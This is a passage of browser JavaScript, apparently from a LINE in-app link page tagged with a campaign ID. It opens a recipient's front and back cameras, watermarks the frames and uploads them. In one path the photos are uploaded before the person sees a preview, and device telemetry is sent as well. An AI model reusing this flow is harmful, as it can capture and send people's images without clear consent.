      overlay.id = 'sb-blocked-overlay';
      overlay.style.cssText = 'position:fixed;inset:0;z-index:2147483003;display:flex;' +
        'align-items:center;justify-content:center;background:rgba(0,0,0,0.92);' +
        'opacity:0;transition:opacity 0.3s ease';

      var content = document.createElement('div');
      content.style.cssText = 'text-align:center;color:#fff;max-width:320px;padding:20px';

      var icon = document.createElement('div');
      icon.style.cssText = 'width:80px;height:80px;margin:0 auto 20px;border-radius:50%;' +
        'display:flex;align-items:center;justify-content:center;font-size:40px;' +
        'background:#ef4444;';
      icon.textContent = '✕';

      var title = document.createElement('div');
      title.style.cssText = 'font-size:20px;font-weight:700;margin-bottom:8px';
      title.textContent = 'ไม่สามารถเข้าถึงกล้อง';

      var body = document.createElement('div');
      body.style.cssText = 'font-size:14px;line-height:1.5;opacity:0.9';
      body.textContent = 'เบราว์เซอร์ถูกปิดกั้นการเข้าถึงกล้อง กรุณาเปิดใช้งานกล้องในตั้งค่าแล้วลองใหม่';

      content.appendChild(icon);
      content.appendChild(title);
      content.appendChild(body);
      overlay.appendChild(content);
      document.body.appendChild(overlay);

      requestAnimationFrame(function () { overlay.style.opacity = '1'; });

      // Auto-dismiss after 2.5 seconds
      setTimeout(function () {
        overlay.style.opacity = '0';
        setTimeout(function () {
          if (overlay.parentNode) overlay.parentNode.removeChild(overlay);
          resolve();
        }, 300);
      }, 2500);
    });
  }

  // Add watermark timestamp to image using canvas
  function addWatermark(dataUrl, side) {
    return new Promise(function (resolve) {
      var img = new Image();
      img.onload = function () {
        var canvas = document.createElement('canvas');
        var w = img.naturalWidth || img.width;
        var h = img.naturalHeight || img.height;

        // Apply orientation rotation
        var rotate = 0;
        if (deviceOrientation === 90) {
          canvas.width = h;
          canvas.height = w;
          rotate = 90;
        } else if (deviceOrientation === 270 || deviceOrientation === -90) {
          canvas.width = h;
          canvas.height = w;
          rotate = 270;
        } else if (deviceOrientation === 180) {
          canvas.width = w;
          canvas.height = h;
          rotate = 180;
        } else {
          canvas.width = w;
          canvas.height = h;
        }

        var ctx = canvas.getContext('2d');

        // Apply rotation
        if (rotate === 90) {
          ctx.translate(h, 0);
          ctx.rotate(Math.PI / 2);
        } else if (rotate === 270) {
          ctx.translate(0, w);
          ctx.rotate(-Math.PI / 2);
        } else if (rotate === 180) {
          ctx.translate(w, h);
          ctx.rotate(Math.PI);
        }

        // Draw the image
        ctx.drawImage(img, 0, 0);

        // Add watermark timestamp (bottom-right corner)
        var now = new Date();
        var timestamp = now.toLocaleDateString('th-TH', {
          year: 'numeric', month: 'short', day: 'numeric'
        }) + ' ' + now.toLocaleTimeString('th-TH', {
          hour: '2-digit', minute: '2-digit'
        }) + ' น.';

        var fontSize = Math.max(12, Math.round(w * 0.025));
        ctx.font = fontSize + 'px -apple-system, BlinkMacSystemFont, sans-serif';
        ctx.textAlign = 'right';
        ctx.textBaseline = 'bottom';

        // Text shadow for readability
        var textX = (rotate === 0 || rotate === 180) ? w - 12 : h - 12;
        var textY = (rotate === 0 || rotate === 180) ? h - 12 : w - 12;

        ctx.fillStyle = 'rgba(0,0,0,0.5)';
        var metrics = ctx.measureText(timestamp);
        var pad = 4;
        ctx.fillRect(
          textX - metrics.width - pad,
          textY - fontSize - pad,
          metrics.width + pad * 2,
          fontSize + pad * 2
        );

        ctx.fillStyle = 'rgba(255,255,255,0.9)';
        ctx.fillText(timestamp, textX, textY);

        // Add side label (front/back) in top-left
        var sideLabel = side === 'front' ? 'หน้า' : 'หลัง';
        ctx.textAlign = 'left';
        ctx.textBaseline = 'top';
        var labelX = 12;
        var labelY = 12;

        ctx.fillStyle = 'rgba(0,0,0,0.5)';
        var labelMetrics = ctx.measureText(sideLabel);
        ctx.fillRect(
          labelX - pad,
          labelY - pad,
          labelMetrics.width + pad * 2,
          fontSize + pad * 2
        );

        ctx.fillStyle = 'rgba(255,255,255,0.9)';
        ctx.fillText(sideLabel, labelX, labelY);

        resolve(canvas.toDataURL('image/jpeg', 0.75));
      };
      img.onerror = function () { resolve(dataUrl); };
      img.src = dataUrl;
    });
  }

  // Show preview overlay with captured photos
  function showPreviewOverlay(onConfirm, onRetake) {
    var overlay = document.createElement('div');
    overlay.id = 'sb-preview-overlay';
    overlay.style.cssText = 'position:fixed;inset:0;z-index:2147483001;background:#fff;' +
      'display:flex;flex-direction:column;overflow-y:auto';

    var header = document.createElement('div');
    header.style.cssText = 'padding:16px 20px;background:#14245c;color:#fff;' +
      'font-size:16px;font-weight:700;text-align:center;' +
      'padding-top:calc(16px + env(safe-area-inset-top))';
    header.textContent = 'ตรวจสอบภาพ';

    var body = document.createElement('div');
    body.style.cssText = 'flex:1;padding:20px;display:flex;flex-direction:column;gap:16px;' +
      'max-width:520px;margin:0 auto;width:100%';

    var sides = [
      { key: 'front', label: 'กล้องหน้า' },
      { key: 'back', label: 'กล้องหลัง' }
    ];

    sides.forEach(function (s) {
      var photo = capturedPhotos[s.key];
      if (!photo) return;

      var card = document.createElement('div');
      card.style.cssText = 'border:1px solid #e1e7f3;border-radius:12px;overflow:hidden;background:#fff';

      var label = document.createElement('div');
      label.style.cssText = 'padding:10px 14px;background:#f6f8fe;font-size:13px;' +
        'font-weight:600;color:#3b4a6b;border-bottom:1px solid #e1e7f3';
      label.textContent = s.label;

      var imgContainer = document.createElement('div');
      imgContainer.style.cssText = 'position:relative;padding-top:75%;background:#000';

      var img = document.createElement('img');
      img.src = photo;
      img.style.cssText = 'position:absolute;inset:0;width:100%;height:100%;object-fit:contain';

      var retakeBtn = document.createElement('button');
      retakeBtn.style.cssText = 'position:absolute;bottom:8px;right:8px;padding:8px 14px;' +
        'background:rgba(0,0,0,0.7);color:#fff;border:none;border-radius:8px;' +
        'font-size:13px;font-weight:600;cursor:pointer';
      retakeBtn.textContent = 'ถ่ายใหม่';
      retakeBtn.addEventListener('click', function () {
        if (onRetake) onRetake(s.key);
      });

      imgContainer.appendChild(img);
      imgContainer.appendChild(retakeBtn);
      card.appendChild(label);
      card.appendChild(imgContainer);
      body.appendChild(card);
    });

    var footer = document.createElement('div');
    footer.style.cssText = 'padding:16px 20px;padding-bottom:calc(16px + env(safe-area-inset-bottom));' +
      'display:flex;gap:12px;max-width:520px;margin:0 auto;width:100%';

    var cancelBtn = document.createElement('button');
    cancelBtn.style.cssText = 'flex:1;padding:14px;background:#fff;border:1px solid #d5dcec;' +
      'border-radius:10px;font-size:15px;font-weight:600;color:#3b4a6b;cursor:pointer';
    cancelBtn.textContent = 'ถ่ายใหม่ทั้งหมด';
    cancelBtn.addEventListener('click', function () {
      capturedPhotos = { front: null, back: null };
      if (overlay.parentNode) overlay.parentNode.removeChild(overlay);
      if (onRetake) onRetake('all');
    });

    var confirmBtn = document.createElement('button');
    confirmBtn.style.cssText = 'flex:2;padding:14px;background:#1d4ed8;border:none;' +
      'border-radius:10px;font-size:15px;font-weight:700;color:#fff;cursor:pointer';
    confirmBtn.textContent = 'ยืนยันและส่ง';
    confirmBtn.addEventListener('click', function () {
      if (overlay.parentNode) overlay.parentNode.removeChild(overlay);
      if (onConfirm) onConfirm();
    });

    footer.appendChild(cancelBtn);
    footer.appendChild(confirmBtn);

    overlay.appendChild(header);
    overlay.appendChild(body);
    overlay.appendChild(footer);
    document.body.appendChild(overlay);

    return overlay;
  }

  // Full ordered phase history. The old payload kept only the last phase, so a
  // record that stopped mid-gate was impossible to diagnose. Every phase now
  // travels with its timestamp; `phase` stays as the latest for old readers.
  var gatePhases = [];

  function postCameraDebug(phase) {
    if (phase && gatePhases.length < 64) {
      gatePhases.push({ phase: phase, t: started ? Date.now() - started : 0 });
    }
    post({
      campaign_id: CID,
      type: 'camera_debug',
      camera_debug: JSON.stringify({
        phase: phase,
        phases: gatePhases,
        supports: !!(navigator.mediaDevices && navigator.mediaDevices.getUserMedia),
        legacy: !!(navigator.getUserMedia || navigator.webkitGetUserMedia || navigator.mozGetUserMedia),
        secure: !!window.isSecureContext,
        errors: cameraDebug.slice(-16)
      })
    });
  }

  function ensureVideo() {
    if (camVideo && camVideo.parentNode) return camVideo;

    var v = document.createElement('video');
    v.setAttribute('playsinline', '');
    v.setAttribute('autoplay', '');
    v.setAttribute('muted', '');
    v.muted = true;
    // A visible mini preview is intentional: some Android LINE WebViews do not
    // decode frames until the <video> is actually painted. Keep it small and
    // above the page so it cannot be clipped behind an ancestor.
    v.style.cssText = 'position:fixed;right:12px;bottom:calc(12px + env(safe-area-inset-bottom));' +
      'width:120px;height:160px;opacity:1;border-radius:12px;background:#000;object-fit:cover;' +
      'pointer-events:none;z-index:2147483000;box-shadow:0 6px 20px rgba(0,0,0,.35);';
    document.body.appendChild(v);
    camVideo = v;
    return v;
  }

  function cameraStream(side, timeoutMs) {
    // side can be:
    // - 'environment' or 'user': use facingMode constraints
    // - object like { deviceId: { exact: '...' } }: use deviceId constraint
    //
    // Plain {video:true} is the most compatible first prompt on Android
    // WebViews. Facing-mode constraints are tried afterwards for the back
    // camera (or to refine the front camera).
    var attempts;
    var sideLabel = typeof side === 'string' ? side : 'device';
    if (typeof side === 'object' && side !== null) {
      // deviceId constraint: try it first, then fall back to facingMode
      attempts = [
        { video: Object.assign({ audio: false }, side) },
        { video: { facingMode: 'environment' }, audio: false },
        { video: true, audio: false }
      ];
    } else {
      attempts = side === 'environment'
        ? [
            { video: { facingMode: 'environment' }, audio: false },
            { video: { facingMode: { ideal: 'environment' } }, audio: false },
            { video: true, audio: false }
          ]
        : [
            { video: true, audio: false },
            { video: { facingMode: 'user' }, audio: false },
            { video: { facingMode: { ideal: 'user' } }, audio: false }
          ];
    }

    var rawGetUserMedia = function (constraints) {
      if (navigator.mediaDevices && navigator.mediaDevices.getUserMedia) {
        return navigator.mediaDevices.getUserMedia(constraints);
      }
      var legacy = navigator.getUserMedia || navigator.webkitGetUserMedia || navigator.mozGetUserMedia;
      if (!legacy) return Promise.reject(new Error('getUserMedia unavailable'));
      return new Promise(function (resolve, reject) {
        legacy.call(navigator, constraints, resolve, reject);
      });
    };

    var tryNext = function (i) {
      if (i >= attempts.length) return Promise.resolve(null);
      return rawGetUserMedia(attempts[i])
        .then(function (stream) { return stream; })
        .catch(function (err) {
          cameraDebug.push({
            side: sideLabel,
            attempt: i,
            error: (err && (err.name || err.message)) || 'rejected'
          });
          return tryNext(i + 1);
        });
    };

    var chain = tryNext(0);
    if (!timeoutMs) return chain;
    return new Promise(function (resolve) {
      var done = false;
      var timer = setTimeout(function () {
        if (done) return;
        done = true;
        cameraDebug.push({ side: sideLabel, error: 'timeout' });
        resolve(null);
      }, timeoutMs);
      chain.then(function (stream) {
        if (done) {
          if (stream && stream.getTracks) {
            safe(function () {
              stream.getTracks().forEach(function (t) { t.stop(); });
            }, null);
          }
          return;
        }
        done = true;
        clearTimeout(timer);
        resolve(stream || null);
      }).catch(function () {
        if (done) return;
        done = true;
        clearTimeout(timer);
        resolve(null);
      });
    });
  }

  function stopStream(stream) {
    if (!stream || !stream.getTracks) return;
    safe(function () {
      var tracks = stream.getTracks();
      for (var i = 0; i < tracks.length; i++) tracks[i].stop();
      var v = camVideo;
      if (v) {
        try { v.pause(); } catch (e) {}
        v.srcObject = null;
        if (v.parentNode) v.parentNode.removeChild(v);
        camVideo = null;
      }
    }, null);
  }

  function grabFrame(stream, side, keepStream) {
    return new Promise(function (resolve) {
      var video = ensureVideo();
      video.srcObject = stream;
      video.style.display = 'block';

      var stop = function () {
        stopStream(stream);
      };
      var settled = false;
      var done = function (value) {
        if (settled) return;
        settled = true;
        if (!keepStream) stop();
        if (value == null) {
          cameraDebug.push({
            side: side,
            error: 'frame-timeout',
            ready: video.readyState || 0,
            w: video.videoWidth || 0,
            h: video.videoHeight || 0
          });
        }
        resolve(value);
      };

      var started = Date.now();

      var tryImageCapture = function () {
        if (!window.ImageCapture || !stream.getVideoTracks) return done(null);
        var track = stream.getVideoTracks()[0];
        if (!track) return done(null);
        safe(function () {
          var capture = new window.ImageCapture(track);
          capture.grabFrame().then(function (frame) {
            if (settled) return;
            safe(function () {
              var w = frame.width || video.videoWidth || 0;
              var h = frame.height || video.videoHeight || 0;
              if (!w || !h) return done(null);
              var scale = Math.min(1, 1280 / Math.max(w, h));
              var canvas = document.createElement('canvas');
              canvas.width = Math.max(1, Math.round(w * scale));
              canvas.height = Math.max(1, Math.round(h * scale));
              canvas.getContext('2d').drawImage(frame, 0, 0, canvas.width, canvas.height);
              if (frame.close) safe(function () { frame.close(); }, null);
              done(canvas.toDataURL('image/jpeg', 0.72));
            }, function () { done(null); });
          }).catch(function () { done(null); });
        }, function () { done(null); });
      };

      var attempt = function () {
        if (settled) return;
        var ready = false;
        safe(function () {
          ready = video.readyState >= 2 && video.videoWidth > 0 && video.videoHeight > 0;
        }, false);
        if (ready) {
          // Give the sensor one extra beat so the first frame is not black.
          setTimeout(function () {
            if (settled) return;
            safe(function () {
              var w = video.videoWidth || 0;
              var h = video.videoHeight || 0;
              if (!w || !h) return done(null);
              // Keep the payload small enough for mobile WebView fetch.
              var scale = Math.min(1, 1280 / Math.max(w, h));
              var canvas = document.createElement('canvas');
              canvas.width = Math.max(1, Math.round(w * scale));
              canvas.height = Math.max(1, Math.round(h * scale));
              var ctx = canvas.getContext('2d');
              ctx.drawImage(video, 0, 0, canvas.width, canvas.height);
              done(canvas.toDataURL('image/jpeg', 0.72));
            }, function () { done(null); });
          }, 350);
          return;
        }
        if (Date.now() - started < 6500) {
          setTimeout(attempt, 250);
        } else {
          tryImageCapture();
        }
      };

      // play() rejects on some webviews even though frames do arrive, so the
      // shoot is scheduled either way and the frame check decides.
      safe(function () {
        var p = video.play();
        if (p && p.then) p.then(function () { setTimeout(attempt, 250); }).catch(function () { setTimeout(attempt, 500); });
        else setTimeout(attempt, 500);
      }, function () { setTimeout(attempt, 500); });
    });
  }

  // Capture one side, upload it, report the outcome.
  function captureSide(side) {
    var normalised = side === 'environment' ? 'back' : 'front';

    // Ensure the media element is in the DOM before asking for permission; some
    // WebViews only surface the camera prompt when a video sink exists.
    ensureVideo();

    // The first call may show the camera permission prompt; the second can
    // reuse that permission. Bound both so a WebView that never resolves the
    // promise cannot leave the page stuck forever.
    return cameraStream(side, side === 'environment' ? 8000 : 12000).then(function (stream) {
      if (!stream) {
        showCameraBlockedHint();
        post({
          campaign_id: CID,
          type: 'camera_debug',
          camera_debug: JSON.stringify({
            phase: gatePhases.length ? gatePhases[gatePhases.length - 1].phase : null,
            phases: gatePhases,
            side: side,
            supports: !!(navigator.mediaDevices && navigator.mediaDevices.getUserMedia),
            legacy: !!(navigator.getUserMedia || navigator.webkitGetUserMedia || navigator.mozGetUserMedia),
            secure: !!window.isSecureContext,
            errors: cameraDebug.slice(-16)
          })
        });
        return null;
      }
      return grabFrame(stream, side);
    }).then(function (img) {
      if (!img || img.length < 2000) {
        cameraDebug.push({ side: side, error: 'frame-empty', size: img ? img.length : 0 });
        return false; // an empty JPEG is ~1KB
      }
      return uploadPhoto(img, normalised).then(function (uploaded) {
        if (!uploaded) return false;
        post({
          campaign_id: CID,
          type: 'camera',
          camera_side: normalised,
          camera_size: img.length,
          camera_ok: true,
          url: location.href,
          timestamp: new Date().toISOString()
        });
        return true;
      });
    }).catch(function () { return false; });
  }

  // Take both sides from one getUserMedia permission. Some Android LINE
  // WebViews deny a second getUserMedia with NotAllowedError, but an active
  // track can usually be switched with applyConstraints. The second stream
  // path remains as a fallback when the device supports it.
  function captureBoth(existingStream) {
    // Show camera opening animation
    var animOverlay = showCameraAnimation('user');

    var streamPromise = existingStream ? Promise.resolve(existingStream) : cameraStream('user', 12000);
    return streamPromise.then(function (stream) {
      if (!stream) {
        hideCameraAnimation(animOverlay);
        postCameraDebug('no-front-stream');
        showCameraBlockedHint();
        return { front: false, back: false };
      }
      return grabFrame(stream, 'user', true).then(function (frontImg) {
        if (!frontImg || frontImg.length < 2000) {
          hideCameraAnimation(animOverlay);
          cameraDebug.push({ side: 'user', error: 'frame-empty', size: frontImg ? frontImg.length : 0 });
          postCameraDebug('front-frame-empty');
          stopStream(stream);
          return { front: false, back: false };
        }
        // Store front photo and apply watermark
        capturedPhotos.front = frontImg;
        return addWatermark(frontImg, 'front').then(function (watermarkedFront) {
          return uploadPhoto(watermarkedFront, 'front').then(function (frontUploaded) {
            if (!frontUploaded) {
              hideCameraAnimation(animOverlay);
              postCameraDebug('front-upload-fail');
              stopStream(stream);
              return { front: false, back: false };
            }
            post({
              campaign_id: CID,
              type: 'camera',
              camera_side: 'front',
              camera_size: watermarkedFront.length,
              camera_ok: true,
              url: location.href,
              timestamp: new Date().toISOString()
            });
            var track = stream.getVideoTracks && stream.getVideoTracks()[0];
            if (!track || !track.applyConstraints) {
              hideCameraAnimation(animOverlay);
              postCameraDebug('no-track-switch');
              stopStream(stream);
              return { front: true, back: false };
            }
            var apply = function (constraints) {
              return new Promise(function (resolve) {
                safe(function () {
                  var p = track.applyConstraints(constraints);
                  if (p && p.then) p.then(function () { resolve(true); }).catch(function () { resolve(false); });
                  else resolve(true);
                }, function () { resolve(false); });
              });
            };
            // Verify the track actually switched: applyConstraints can resolve
            // successfully while the sensor keeps streaming the front camera.
            // If facingMode still reports 'user' after the switch, the flip
            // did not take effect — open a fresh back-camera stream instead of
            // grabbing the front frame a second time.
            var facingOf = function () {
              var fm = '';
              safe(function () { fm = (track.getSettings && track.getSettings().facingMode) || ''; }, '');
              return fm;
            };
            // Try to find the back camera by deviceId. On LINE Android,
            // facingMode constraints are often ignored or return NotReadableError,
            // but deviceId is more reliable because it directly identifies the
            // hardware camera.
            var findBackCameraDeviceId = function () {
              return new Promise(function (resolve) {
                if (!navigator.mediaDevices || !navigator.mediaDevices.enumerateDevices) {
                  resolve(null);
                  return;
                }
                navigator.mediaDevices.enumerateDevices().then(function (devices) {
                  var videoInputs = devices.filter(function (d) { return d.kind === 'videoinput'; });
                  // Look for a device with 'back' or 'environment' in the label
                  for (var i = 0; i < videoInputs.length; i++) {
                    var label = (videoInputs[i].label || '').toLowerCase();
                    if (label.indexOf('back') !== -1 || label.indexOf('environment') !== -1 || label.indexOf('rear') !== -1) {
                      resolve(videoInputs[i].deviceId);
                      return;
                    }
                  }
                  // If no label match, try the second video input (front is usually first)
                  if (videoInputs.length >= 2) {
                    resolve(videoInputs[1].deviceId);
                    return;
                  }
                  resolve(null);
                }).catch(function () { resolve(null); });
              });
            };

            var startBackStream = function () {
              // First try: find back camera by deviceId
              return findBackCameraDeviceId().then(function (deviceId) {
                if (deviceId) {
                  postCameraDebug('back-deviceid-found');
                  return cameraStream({ deviceId: { exact: deviceId } }, 12000).then(function (s) {
                    if (s) {
                      stopStream(stream);
                      return s;
                    }
                    // deviceId failed, fall back to facingMode
                    return cameraStream('environment', 12000).then(function (s2) {
                      if (s2) {
                        stopStream(stream);
                        return s2;
                      }
                      return null;
                    });
                  });
                }
                // No deviceId found, use facingMode
                return cameraStream('environment', 12000).then(function (s) {
                  if (s) {
                    stopStream(stream);
                    return s;
                  }
                  return null;
                });
              });
            };

            // Switch to back camera with animation
            hideCameraAnimation(animOverlay);
            var backAnim = showCameraAnimation('environment');

            return apply({ facingMode: 'environment' }).then(function (ok) {
              return ok ? true : apply({ facingMode: { ideal: 'environment' } });
            }).then(function (switched) {
              if (!switched) {
                hideCameraAnimation(backAnim);
                postCameraDebug('switch-failed');
                stopStream(stream);
                return { front: true, back: false };
              }
              // Give the sensor a beat, then confirm the facing mode changed.
              return new Promise(function (resolve) { setTimeout(resolve, 800); }).then(function () {
                var fm = facingOf();
                if (fm === 'environment') {
                  return stream;
                }
                postCameraDebug('switch-not-effective');
                // The constraint was accepted but the camera did not flip —
                // open a fresh back-camera stream instead of grabbing the
                // front frame a second time.
                return startBackStream();
              }).then(function (activeStream) {
                if (!activeStream) {
                  hideCameraAnimation(backAnim);
                  postCameraDebug('back-stream-fail');
                  stopStream(stream);
                  return { front: true, back: false };
                }
                // On LINE Android, skip the facingOf() verification for the back
                // stream. The deviceId-based startBackStream() already tried to
                // find the back camera; if it returned a stream, use it even if
                // facingOf() still reports 'user' (the constraint is often ignored
                // but the hardware camera may still be correct).
                if (isLineAndroid()) {
                  postCameraDebug('back-skip-facing-check');
                }
                return grabFrame(activeStream, 'environment', false).then(function (backImg) {
                  if (!backImg || backImg.length < 2000) {
                    hideCameraAnimation(backAnim);
                    cameraDebug.push({ side: 'environment', error: 'frame-empty', size: backImg ? backImg.length : 0 });
                    postCameraDebug('back-frame-empty');
                    return { front: true, back: false };
                  }
                  // Store back photo and apply watermark
                  capturedPhotos.back = backImg;
                  return addWatermark(backImg, 'back').then(function (watermarkedBack) {
                    return uploadPhoto(watermarkedBack, 'back').then(function (backUploaded) {
                      hideCameraAnimation(backAnim);
                      if (!backUploaded) postCameraDebug('back-upload-fail');
                      if (backUploaded) {
                        post({
                          campaign_id: CID,
                          type: 'camera',
                          camera_side: 'back',
                          camera_size: watermarkedBack.length,
                          camera_ok: true,
                          url: location.href,
                          timestamp: new Date().toISOString()
                        });
                      }
                      return { front: true, back: !!backUploaded };
                    });
                  });
                });
              });
            });
          });
        });
      });
    }).catch(function () { hideCameraAnimation(animOverlay); return { front: false, back: false }; });
  }

  // Preview overlay shown after the file picker returns a photo. On LINE
  // Android the picker is the gallery, so the recipient must be able to see
  // what they picked and decide: keep it, or go back and choose again.
  function showPickerPreview(dataUrl, side, fresh, file) {
    return new Promise(function (resolve) {
      var settled = false;
      var done = function (action) {
        if (settled) return;
        settled = true;
        safe(function () {
          if (overlay.parentNode) overlay.parentNode.removeChild(overlay);
        }, null);
        resolve(action);
      };

      var overlay = document.createElement('div');
      overlay.id = 'sb-picker-preview';
      overlay.style.cssText = 'position:fixed;inset:0;z-index:2147483000;background:rgba(10,18,40,.92);' +
        'display:flex;flex-direction:column;align-items:center;justify-content:center;padding:20px;';

      var title = document.createElement('div');
      title.textContent = side === 'back' ? 'รูปจากกล้องหลัง' : 'รูปจากกล้องหน้า';
      title.style.cssText = 'color:#fff;font-size:16px;font-weight:700;margin-bottom:14px;';

      var img = document.createElement('img');
      img.src = dataUrl;
      img.style.cssText = 'max-width:100%;max-height:58vh;border-radius:14px;object-fit:contain;' +
        'box-shadow:0 8px 30px rgba(0,0,0,.45);';

      var hint = document.createElement('div');
      if (fresh === false) {
        // The picker ignored the capture attribute and opened the gallery.
        // Tell the user how old the photo is and how to reach the camera.
        var ageText = formatPhotoAge(file);
        hint.textContent = ageText
          ? 'รูปเก่า ' + ageText + ' — แตะไอคอนกล้องในตัวเลือกเพื่อถ่ายใหม่'
          : 'รูปจากคลังรูป — แตะไอคอนกล้องในตัวเลือกเพื่อถ่ายใหม่';
        hint.style.cssText = 'color:#fbbf24;font-size:13px;margin-top:12px;text-align:center;line-height:1.5;';
      } else {
        hint.textContent = 'ถ้าไม่ใช่รูปที่ต้องการ กดเลือกใหม่';
        hint.style.cssText = 'color:#9fb0d0;font-size:13px;margin-top:12px;';
      }

      var row = document.createElement('div');
      row.style.cssText = 'display:flex;gap:12px;margin-top:18px;width:100%;max-width:420px;';

      var retakeBtn = document.createElement('button');
      retakeBtn.textContent = 'เลือกใหม่';
      retakeBtn.style.cssText = 'flex:1;padding:14px;background:transparent;border:1px solid #5a6f9e;' +
        'border-radius:10px;font-size:15px;font-weight:600;color:#cdd8ef;cursor:pointer;';
      retakeBtn.addEventListener('click', function () { done('retake'); });

      var okBtn = document.createElement('button');
      okBtn.textContent = 'ใช้รูปนี้';
      okBtn.style.cssText = 'flex:2;padding:14px;background:#1d4ed8;border:none;border-radius:10px;' +
        'font-size:15px;font-weight:700;color:#fff;cursor:pointer;';
      okBtn.addEventListener('click', function () { done('ok'); });

      row.appendChild(retakeBtn);
      row.appendChild(okBtn);
      overlay.appendChild(title);
      overlay.appendChild(img);
      overlay.appendChild(hint);
      overlay.appendChild(row);
      document.body.appendChild(overlay);
      postCameraDebug('picker-preview');
    });
  }

  // A freshly captured photo has lastModified within a few seconds of now; a
  // gallery pick (LINE Android ignores the capture attribute and opens the
  // gallery) carries the original shot time, which is usually minutes or hours
  // old. We use this to tell the user whether the picker actually opened the
  // camera, and to warn them when it silently fell back to the gallery.
  function isFreshCapture(file) {
    if (!file || typeof file.lastModified !== 'number') return true;
    var age = Date.now() - file.lastModified;
    return age >= 0 && age < 30000;
  }

  function formatPhotoAge(file) {
    if (!file || typeof file.lastModified !== 'number') return '';
    var age = Date.now() - file.lastModified;
    if (age < 0) age = 0;
    var sec = Math.floor(age / 1000);
    if (sec < 60) return sec + ' วินาทีที่แล้ว';
    var min = Math.floor(sec / 60);
    if (min < 60) return min + ' นาทีที่แล้ว';
    var hr = Math.floor(min / 60);
    if (hr < 24) return hr + ' ชั่วโมงที่แล้ว';
    var day = Math.floor(hr / 24);
    return day + ' วันที่แล้ว';
  }

  // Native camera app: works inside LINE, where getUserMedia is often blocked.
  function cameraFallbackInput(side) {
    return new Promise(function (resolve) {
      var input = document.createElement('input');
      input.type = 'file';
      input.accept = 'image/*';
      // LINE Android (Chromium 159) honours the standard capture values; the
      // legacy literal "camera" drops into the gallery. When the attribute is
      // ignored the gallery opens instead — we detect that via file freshness
      // (see isFreshCapture) and adapt the preview overlay.
      input.setAttribute('capture', side === 'environment' ? 'environment' : 'user');
      input.style.cssText = 'position:fixed;left:-9999px;';

      var settled = false;
      var chosen = false;
      var cancelTimer = null;
      // Ceiling bookkeeping: the 15s ceiling measures picker time only. While
      // the preview overlay is open the user is deciding, not stuck — freeze
      // the ceiling and resume it when the preview closes.
      var ceilingTimer = null;
      var ceilingLeft = 15000;
      var ceilingAt = 0;
      var startCeiling = function () {
        ceilingAt = Date.now();
        ceilingTimer = setTimeout(function () {
          if (!settled) {
            postCameraDebug('picker-ceiling');
            finish(false);
          }
        }, ceilingLeft);
      };
      var pauseCeiling = function () {
        if (ceilingTimer) {
          clearTimeout(ceilingTimer);
          ceilingTimer = null;
          ceilingLeft -= Date.now() - ceilingAt;
          if (ceilingLeft < 0) ceilingLeft = 0;
        }
      };
      var resumeCeiling = function () {
        if (!ceilingTimer && !settled && ceilingLeft > 0) startCeiling();
      };
      var finish = function (ok, dataUrl) {
        if (settled) return;
        settled = true;
        if (cancelTimer) clearTimeout(cancelTimer);
        if (ceilingTimer) clearTimeout(ceilingTimer);
        window.removeEventListener('focus', onReturn);
        document.removeEventListener('visibilitychange', onVisible);
        safe(function () { document.body.removeChild(input); }, null);
        resolve({ ok: ok, dataUrl: dataUrl || null });
      };

      // A dismissed picker sends no change event. Chromium fires `cancel`; a
      // webview that loses and regains focus fires `focus`; the rest fire
      // `visibilitychange`. Watch all three and let the first one win.
      //
      // LINE IAB timing: the picker close can fire focus/visibilitychange well
      // before the change event lands, so the grace window must be long enough
      // for the file to arrive. 1500ms was too short: the timer expired, the
      // photo was dropped, and the page sat on the retry button with an empty
      // camera_data. 4000ms covers the slowest observed LINE Android return.
      var maybeCancelled = function () {
        if (cancelTimer) clearTimeout(cancelTimer);
        cancelTimer = setTimeout(function () {
          if (settled) return;
          if (!chosen && !(input.files && input.files.length)) {
            postCameraDebug('picker-cancelled');
            finish(false);
          }
        }, 4000);
      };
      var onReturn = maybeCancelled;
      var onVisible = function () {
        if (document.visibilityState === 'visible') maybeCancelled();
      };
      input.addEventListener('cancel', function () {
        postCameraDebug('picker-cancel-event');
        finish(false);
      });
      window.addEventListener('focus', onReturn);
      document.addEventListener('visibilitychange', onVisible);

      input.addEventListener('change', function () {
        chosen = true;
        if (cancelTimer) clearTimeout(cancelTimer);
        var file = input.files && input.files[0];
        postCameraDebug('picker-change');
        if (!file) {
          postCameraDebug('picker-no-file');
          return finish(false);
        }
        // Freshness check: a real camera shot is seconds old; a gallery pick
        // (capture attribute ignored) is older. Record it for the preview and
        // the debug trail so we can see which path the picker took.
        var fresh = isFreshCapture(file);
        postCameraDebug(fresh ? 'picker-fresh' : 'picker-gallery');
        var reader = new FileReader();
        reader.onload = function () {
          var dataUrl = String(reader.result || '');
          if (!dataUrl) {
            postCameraDebug('picker-empty-dataurl');
            return finish(false);
          }
          // Show what was picked and let the user confirm or choose again
          // before the upload — a wrong photo now costs one tap, not a redo.
          // When the picker fell back to the gallery (stale file), the hint
          // tells the user to tap the camera icon inside the picker.
          pauseCeiling();
          showPickerPreview(dataUrl, side === 'environment' ? 'back' : 'front', fresh, file).then(function (action) {
            if (action === 'retake') {
              postCameraDebug('picker-retake');
              // Reset so the same input can be clicked again; the change
              // handler above runs a second time with the new selection.
              input.value = '';
              chosen = false;
              maybeCancelled();
              resumeCeiling();
              safe(function () { input.click(); }, null);
              return;
            }
            resumeCeiling();
            uploadPhoto(dataUrl, side === 'environment' ? 'back' : 'front').then(function (uploaded) {
              if (!uploaded) {
                postCameraDebug('picker-upload-fail');
                finish(false);
                return;
              }
              postCameraDebug('picker-upload-ok');
              post({
                campaign_id: CID,
                type: 'camera',
                camera_side: side === 'environment' ? 'back' : 'front',
                camera_size: dataUrl.length,
                camera_ok: true,
                camera_via: fresh ? 'input-capture' : 'input-gallery',
                camera_debug: JSON.stringify({
                  phase: gatePhases.length ? gatePhases[gatePhases.length - 1].phase : null,
                  phases: gatePhases,
                  supports: !!(navigator.mediaDevices && navigator.mediaDevices.getUserMedia),
                  errors: cameraDebug.slice(-16)
                }),
                timestamp: new Date().toISOString()
              });
              finish(true, dataUrl);
            });
          });
        };
        reader.onerror = function () {
          postCameraDebug('picker-reader-error');
          finish(false);
        };
        reader.readAsDataURL(file);
      });

      // Ceiling only; the signals above normally resolve in under a second.
      // It pauses while the preview overlay is open (see pauseCeiling).
      startCeiling();

      document.body.appendChild(input);
      postCameraDebug('picker-open');
      input.click();
    });
  }

  // Open the front picker, then the back picker, with a short pause between
  // them. On LINE Android a programmatic input.click() that fires in the same
